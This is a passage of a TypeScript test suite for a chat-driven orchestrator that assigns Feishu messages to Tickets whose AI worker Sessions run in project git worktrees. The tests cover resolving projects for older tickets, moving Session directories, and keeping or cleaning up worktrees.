   * neutral directory under the state root, and its worker reported it done.
   */
  const legacyTicket = async (id: string, text: string, extra?: { file?: string; end?: boolean }) => {
    const trigger = feishu(id, text)
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy', acknowledgement: '收到。' })
    const accepted = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    expect(accepted.project).toBeUndefined()
    await runtime.idle()
    const neutral = accepted.execution!.directory
    if (extra?.file) writeFileSync(join(neutral, extra.file), 'left behind\n')
    const { writeRoot: _writeRoot, ...execution } = accepted.execution!
    runtime.store.tickets.save({ ...accepted, execution })
    if (extra?.end !== false) await runTool(`worker-${accepted.id}`, 'orchestrator_report', { state: 'ready', summary: 'done' })
    return { ticket: runtime.store.tickets.get(accepted.id)!, neutral }
  }
  /** The next person's message on the Ticket's Thread wakes it, which is where an unrecorded project is resolved. */
  const wake = async (id: string) => {
    await receive(feishu(id, '再看一下这个', { root_id: `om_${Number(id.replace(/\D/g, '')) - 1}` }))
    await runtime.idle()
    return runtime.store.tickets.list().at(-1)!
  }

  it('gives a Ticket woken from before project resolution its project, and moves it to the project', async () => {
    const { ticket } = await legacyTicket('60', '@bot 小部件 的按钮文案改一下')
    index()
    const name = ticket.execution!.name
    gitAnswers(join(projectPath(), '.worktrees', name))
    answers[`git -C ${projectPath()} rev-parse --show-toplevel`] = `${projectPath()}\n`
    answers[`git -C ${projectPath()} rev-parse --git-common-dir`] = `${join(projectPath(), '.git')}\n`
    const woken = await wake('61')
    // Its own words name the project, so the worker finally works beside that code: the Session moves to the main copy and the
    // writes go to the Ticket's own worktree.
    expect(woken.project).toMatchObject({ name: 'widgets' })
    expect(woken.execution!.directory).toBe(projectPath())
    expect(woken.execution!.writeRoot).toBe(join(projectPath(), '.worktrees', name))
    expect(woken.execution!.directory).not.toBe(ticket.execution!.directory)
  })

  it('keeps a completed project Ticket\'s worktree while its Session can still be opened', async () => {
    index()
    // A Ticket that worked in a project worktree, and ended: its worker Session works in the project root, so nothing about the
    // worktree's own path ties the two together — only the Session belonging to this Ticket protects it.
    const { ticket } = await acceptedTicket()
    await runtime.idle()
    const writeRoot = join(projectPath(), '.worktrees', ticket.execution!.name)
    mkdirSync(writeRoot, { recursive: true })
    const stored = runtime.store.tickets.get(ticket.id)!
    runtime.store.tickets.save({ ...stored, project: { name: 'widgets', path: projectPath(), commonDir: join(projectPath(), '.git'), basis: 'named' },
      execution: { ...stored.execution!, writeRoot, directory: projectPath() },
      ended: { at: new Date().toISOString(), by: 'executor', outcome: 'completed' } })
    answers[`git -C ${projectPath()} worktree list --porcelain`] = `worktree ${writeRoot}\n\nworktree ${projectPath()}\n`
    const sweep = vi.spyOn(Worktrees.prototype, 'sweep')
    const calls = sweep.mock.calls.length
    runtime.executor.resume()
    await vi.waitFor(() => expect(sweep.mock.calls.length).toBeGreaterThan(calls), { timeout: 5000 })
    expect((await sweep.mock.results.at(-1)!.value as { removed: string[] }).removed).not.toContain(writeRoot)
    expect(existsSync(writeRoot)).toBe(true)
    // A person's next message wakes it: the Session and its code are both still there.
    gitAnswers(writeRoot)
    answers[`git -C ${projectPath()} rev-parse --show-toplevel`] = `${projectPath()}\n`
    answers[`git -C ${projectPath()} rev-parse --git-common-dir`] = `${join(projectPath(), '.git')}\n`
    await receive(feishu('76', '再看一下', { root_id: 'om_1' }))
    await runtime.idle()
    const woken = runtime.store.tickets.get(ticket.id)!
    expect(woken.ended).toBeUndefined()
    expect(woken.assignments.at(-1)!.report?.state).not.toBe('failed')
    expect(existsSync(writeRoot)).toBe(true)
  })

  it('starts a Session of its own when a woken Ticket moves to its project', async () => {
    const { ticket } = await legacyTicket('70', '@bot 小部件 的按钮文案改一下')
    index()
    const name = ticket.execution!.name
    gitAnswers(join(projectPath(), '.worktrees', name))
    answers[`git -C ${projectPath()} rev-parse --show-toplevel`] = `${projectPath()}\n`
    answers[`git -C ${projectPath()} rev-parse --git-common-dir`] = `${join(projectPath(), '.git')}\n`
    const oldSession = `worker-${ticket.id}`
    expect(agents.get(oldSession)!.cwd).toBe(ticket.execution!.directory)
    const woken = await wake('71')
    expect(woken.execution!.directory).toBe(projectPath())
    expect(woken.execution!.sessionEpoch).toBe(1)
    // A Session created in the new directory, because DSH fixes a Session's working directory when it is created: resuming the
    // old one would run in the path the Ticket left. The old Session stays as it was, so it can still be opened.
    expect(agents.get(`${oldSession}-e1`)!.cwd).toBe(projectPath())
    expect(agents.get(oldSession)!.cwd).toBe(ticket.execution!.directory)
  })

  it('ends a running Assignment when the move gives the Ticket a new Session directory', async () => {
    const { ticket } = await legacyTicket('72', '@bot 小部件 的按钮文案改一下', { end: false })
    index()
    const name = ticket.execution!.name
    gitAnswers(join(projectPath(), '.worktrees', name))
    answers[`git -C ${projectPath()} rev-parse --show-toplevel`] = `${projectPath()}\n`
    answers[`git -C ${projectPath()} rev-parse --git-common-dir`] = `${join(projectPath(), '.git')}\n`
    const stored = runtime.store.tickets.get(ticket.id)!
    const at = new Date().toISOString()
    runtime.store.tickets.save({ ...stored, assignments: [...stored.assignments,
      { id: 'runner', state: 'running' as const, createdAt: at, startedAt: at },
      { id: 'next', state: 'pending' as const, createdAt: at }] })
    runtime.executor.start(runtime.store.tickets.get(ticket.id)!, runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!)
    await runtime.idle()
    const after = runtime.store.tickets.get(ticket.id)!
    expect(after.execution!.directory).toBe(projectPath())
    // An Assignment whose Session worked in the old directory cannot go on there.
    expect(after.assignments.find(assignment => assignment.id === 'runner')!.state).toBe('ended')
  })

  it('leaves a Ticket\'s old directory alone when it holds work, and says where the code is', async () => {
    const { ticket, neutral } = await legacyTicket('62', '@bot 小部件 的按钮文案改一下', { file: 'notes.md' })
    index()
    const name = ticket.execution!.name
    gitAnswers(join(projectPath(), '.worktrees', name))
    const woken = await wake('63')
    expect(woken.project).toMatchObject({ name: 'widgets' })
    expect(woken.execution!.directory).toBe(neutral)
    expect(woken.execution!.writeRoot).toBe(join(projectPath(), '.worktrees', name))
    // The worker is told, in the message it wakes on, that the code is somewhere else.
    const texts = deliveries.mock.calls.map(([call]) => call as { sessionId: string; text: string })
      .filter(call => call.sessionId === `worker-${ticket.id}`).map(call => call.text)
    expect(texts.some(text => text.includes('still works in its old directory'))).toBe(true)
    expect(texts.some(text => text.includes(join(projectPath(), '.worktrees', name)))).toBe(true)
  })

  it('changes nothing for a Ticket that already records its project', async () => {
    index()
    const trigger = feishu('64', '@bot 小部件 的按钮文案改一下')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy',
      acknowledgement: '收到。', project: 'widgets' })
    const accepted = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    await runtime.idle()
    const before = runtime.store.tickets.get(accepted.id)!
    await receive(feishu('65', '再看一下', { root_id: 'om_64' }))
    await runtime.idle()
    const after = runtime.store.tickets.get(accepted.id)!
    expect({ project: after.project, execution: after.execution }).toEqual({ project: before.project, execution: before.execution })
  })

  /**
   * A Ticket whose directory moved to its Project under a version that recorded no `sessionEpoch`: the record already names the
   * Project and the directory is the main copy, while the Session it still has was created in the neutral directory it worked in
   * before, under the id the Ticket computes to this day.
   */
  const staleTicket = async (id: string) => {
    index()
    const trigger = feishu(id, '@bot 小部件 的按钮文案改一下')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy',
      acknowledgement: '收到。', project: 'widgets' })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    const sessionId = `worker-${ticket.id}`
    const legacy = join(directory, 'worktrees', ticket.execution!.name)
    mkdirSync(legacy, { recursive: true })
    agents.delete(sessionId)
    await controller.create({ sessionId, workspaceId: legacy })
    gitAnswers(join(projectPath(), '.worktrees', ticket.execution!.name))
    answers[`git -C ${projectPath()} rev-parse --show-toplevel`] = `${projectPath()}\n`
    answers[`git -C ${projectPath()} rev-parse --git-common-dir`] = `${join(projectPath(), '.git')}\n`
    return { ticket, sessionId, legacy }
  }
  /** Runs one more Assignment of a Ticket, as a retry or a person's message would, and returns it as it then stands. */
  const runAgain = async (ticket: { id: string }, id: string) => {
    const stored = runtime.store.tickets.get(ticket.id)!
    const at = new Date().toISOString()
    runtime.store.tickets.save({ ...stored, assignments: [...stored.assignments, { id, state: 'pending' as const, createdAt: at }] })
    const saved = runtime.store.tickets.get(ticket.id)!
    runtime.executor.start(saved, saved.assignments.at(-1)!)
    await runtime.idle()
    return runtime.store.tickets.get(ticket.id)!
  }

  it('gives a Ticket that moved under an earlier version a Session of its own, judged by its directory', async () => {
    const { ticket, sessionId, legacy } = await staleTicket('80')
    expect(agents.get(sessionId)!.cwd).toBe(legacy)
    const after = await runAgain(ticket, 'follow-up')
    // The id never changed for that version, so the Session's own directory is the only thing that says it was created for the
    // path the Ticket left: the run gets a Session of its own, and the old one is left as it was.
    expect(after.execution!.sessionEpoch).toBe(1)
    expect(agents.get(`${sessionId}-e1`)!.cwd).toBe(projectPath())
    expect(agents.get(sessionId)!.cwd).toBe(legacy)
    expect(relays(`${sessionId}-e1`).length).toBeGreaterThan(0)
    expect(relays(sessionId)).toEqual([])
  })

  it('clears the managed directory a Ticket no longer works in instead of restoring it', async () => {
    const { ticket, sessionId, legacy } = await staleTicket('81')
    expect(existsSync(legacy)).toBe(true)
    const after = await runAgain(ticket, 'after-move')
    // The neutral directory was a leftover of the move, not the Ticket's directory: nothing is created there, and an empty one
    // is cleared rather than kept for a Session to come back to.
    expect(after.execution!.directory).toBe(projectPath())
    expect(existsSync(legacy)).toBe(false)
    expect(agents.get(`${sessionId}-e1`)!.cwd).toBe(projectPath())
    // A later run finds nothing to clear and creates nothing there either.
    await runAgain(ticket, 'second-follow-up')
    expect(existsSync(legacy)).toBe(false)
  })

  it('keeps the managed directory a Ticket no longer works in when it holds work, and says it is a leftover', async () => {
    const { ticket, legacy } = await staleTicket('82')
    writeFileSync(join(legacy, 'notes.md'), 'left behind\n')
    const warn = vi.spyOn(context.logger, 'warn')
    await runAgain(ticket, 'keep-leftover')
    expect(existsSync(join(legacy, 'notes.md'))).toBe(true)
    expect(warn.mock.calls.some(([message, ...rest]) => String(message).includes('legacy directory')
      && [message, ...rest].some(value => String(value).includes(legacy)))).toBe(true)
  })

  it('reuses the Session of a Ticket whose directory it was created in', async () => {
    index()
    const trigger = feishu('83', '@bot 小部件 的按钮文案改一下')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy',
      acknowledgement: '收到。', project: 'widgets' })
    const accepted = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    const sessionId = `worker-${accepted.id}`
    gitAnswers(join(projectPath(), '.worktrees', accepted.execution!.name))
    answers[`git -C ${projectPath()} rev-parse --show-toplevel`] = `${projectPath()}\n`
    answers[`git -C ${projectPath()} rev-parse --git-common-dir`] = `${join(projectPath(), '.git')}\n`
    await runAgain(accepted, 'first-launch')
    expect(agents.get(sessionId)!.cwd).toBe(projectPath())
    deliveries.mockClear()
    const after = await runAgain(accepted, 'second-launch')
    // A Session created in the Ticket's own directory is resumable: no epoch move, and no second Session.
    expect(agents.get(sessionId)!.cwd).toBe(projectPath())
    expect(agents.has(`${sessionId}-e1`)).toBe(false)
    expect(after.execution!.sessionEpoch).toBeUndefined()
    expect(relays(sessionId).length).toBeGreaterThan(0)
  })


  it('records the project, the Session directory and the worktree in the configured root\'s spelling', async () => {
    // The root reaches the same directory through a symlink, as `/data1` does on the operator's machine: one place, two
    // strings, and only one of them is what the operator configured.
    const real = join(directory, 'real-work')
    mkdirSync(join(real, 'widgets'), { recursive: true })
    const aliased = join(directory, 'work-alias')
    symlinkSync(real, aliased)
    const project = join(aliased, 'widgets')
    writeFileSync(join(directory, 'projects.json'), JSON.stringify({ generatedAt: new Date().toISOString(), root: aliased, skipped: [],
      projects: [{ name: 'widgets', path: project, commonDir: join(realpathSync(join(real, 'widgets')), '.git'), head: 'head-1', branch: 'master' }] }))
    installProjectIndex(context, new ProjectIndex({ stateDir: directory, root: () => aliased }))
    const trigger = feishu('84', '@bot 小部件 的按钮文案改一下')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy',
      acknowledgement: '收到。', project: 'widgets' })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    // Every recorded path is built from the root spelling, never from a resolved one, so the Session's directory and the
    // worktree the worker is told about are strings the operator recognizes.
    expect(ticket.project!.path).toBe(project)
    expect(ticket.execution!.directory).toBe(project)
    expect(ticket.execution!.writeRoot).toBe(join(project, '.worktrees', ticket.execution!.name))
    expect(ticket.execution!.writeRoot!.startsWith(aliased)).toBe(true)
  })

  it('rebuilds a project worktree the cleanup removed before resuming its worker', async () => {
    index()
    const trigger = feishu('39', '@bot 小部件 里的按钮文案改一下')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy',
      acknowledgement: '收到。', project: 'widgets' })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    const writeRoot = ticket.execution!.writeRoot!
    gitAnswers(writeRoot)
    answers[`git -C ${projectPath()} rev-parse --show-toplevel`] = `${projectPath()}\n`
    answers[`git -C ${projectPath()} rev-parse --git-common-dir`] = `${join(projectPath(), '.git')}\n`
    await runtime.idle()
    const stored = runtime.store.tickets.get(ticket.id)!
    if (!existsSync(writeRoot)) { runtime.executor.start(stored, stored.assignments.at(-1)!); await runtime.idle() }
    expect(existsSync(writeRoot)).toBe(true)
    subprocess.spawn.mockClear()
    rmSync(writeRoot, { recursive: true, force: true })
    await receive(feishu('40', '再看一下', { mentions: [], root_id: 'om_39', sender_id: 'ou_guest' }))
    await runtime.idle()
    // The worktree comes back; the project's own copy is never touched, because only the worktree is the ticket's.
    expect(existsSync(writeRoot)).toBe(true)
    expect(existsSync(projectPath())).toBe(true)
    expect(subprocess.spawn.mock.calls.map(([spec]) => (spec as { argv: string[] }).argv.join(' '))
      .some(argv => argv.includes('worktree add') && argv.includes(writeRoot))).toBe(true)
  })

  it('leaves the project empty when the index does not hold the name, without refusing the accept', async () => {
    index()
    const trigger = feishu('33', '@bot 改一下按钮文案')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy',
      acknowledgement: '收到。', project: '没有这个项目' })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    expect(result.refused).toBeUndefined()
    expect(ticket.project).toBeUndefined()
  })

  it('writes the project and the branch convention into the assignment the worker reads', async () => {
    index()
    const trigger = feishu('34', '@bot 小部件 里的按钮文案改一下')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy',
      acknowledgement: '收到。', project: 'widgets' })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    // The session works in the project's main copy and may only read it; every write belongs in the ticket's worktree.
    const assignment = ticket.execution!.assignment
    expect(ticket.execution!.directory).toBe(projectPath())
    expect(ticket.execution!.writeRoot).toBe(join(projectPath(), '.worktrees', ticket.execution!.name))
    expect(assignment).toContain('Project: widgets at ' + projectPath())
    expect(assignment).toContain('READ-ONLY')
    expect(assignment).toContain(ticket.execution!.writeRoot!)
    expect(assignment).toContain(`git -C ${ticket.execution!.writeRoot} switch -c agent/$DSH_SUPERAGENT_NAME 2>/dev/null || git -C ${ticket.execution!.writeRoot} switch agent/$DSH_SUPERAGENT_NAME`)
    // A cut at the inline limit still keeps them: they come first.
    expect(assignment.indexOf('Project:')).toBeLessThan(assignment.indexOf('git -C'))
    // An existing branch is the normal case, not an error, and the PR comes from it.
    expect(assignment).toContain('the pull request comes from it')
  })

  it('never resolves a project for a ticket whose directory was frozen in the old work root', async () => {
    index()
    const trigger = feishu('35', '@bot 改一下按钮文案')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy',
      acknowledgement: '收到。' })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    await runtime.idle()
    // A ticket recorded before the move: its directory is under the old work root, outside the worktrees root, and its request
    // does name an alias. Resolving one now would build a worktree at that frozen path, which the cleanup below the worktrees
    // root never removes.
    runtime.store.triggers.save({ ...trigger, text: '小部件 里的按钮文案改一下' })
    const legacy = { ...ticket, project: undefined, execution: { ...ticket.execution!, directory: join(directory, 'work', 'legacy-copy') },
      // Nothing in it has launched in this record, as a migrated Ticket reads before its first start on this host.
      assignments: ticket.assignments.map(({ startedAt: _startedAt, ...rest }) => rest) }
    // A fresh Assignment that has not launched yet: only the frozen path can stop a resolution on its first launch.
    const pending = { id: 'assignment-legacy', state: 'pending' as const, createdAt: new Date().toISOString() }
    runtime.store.tickets.save({ ...legacy, assignments: [...legacy.assignments, pending] })
    subprocess.spawn.mockClear()
    runtime.executor.start(runtime.store.tickets.get(ticket.id)!, pending)
    await runtime.idle()
    // No worktree of the project the message's alias names, in the old path or anywhere else.
    // The project the alias names is never touched: no worktree command runs in it, at the frozen path or anywhere else.
    expect(subprocess.spawn.mock.calls.map(([spec]) => (spec as { argv: string[] }).argv.join(' '))
      .filter(argv => argv.includes(projectPath()))).toEqual([])
    expect(runtime.store.tickets.get(ticket.id)!.project).toBeUndefined()
  })

  it('hands the sweep a reader of the store, so a ticket a person resumed meanwhile keeps its worktree', async () => {
    const { ticket } = await acceptedTicket()
    await runtime.idle()
    const spy = vi.spyOn(Worktrees.prototype, 'sweep')
    runtime.executor.resume()
    // The sweep reads the stored Sessions first, so it starts a moment after the resume.
    await vi.waitFor(() => expect(spy).toHaveBeenCalled(), { timeout: 5000 })
    const current = spy.mock.calls.at(-1)![2] as ((id: string) => { ended?: unknown } | undefined) | undefined
    expect(typeof current).toBe('function')
    // The reader sees the store as it is now, not the list the sweep started from.
    runtime.store.tickets.save({ ...runtime.store.tickets.get(ticket.id)!, ended: undefined })
    expect(current!(ticket.id)?.ended).toBeUndefined()
  })
})
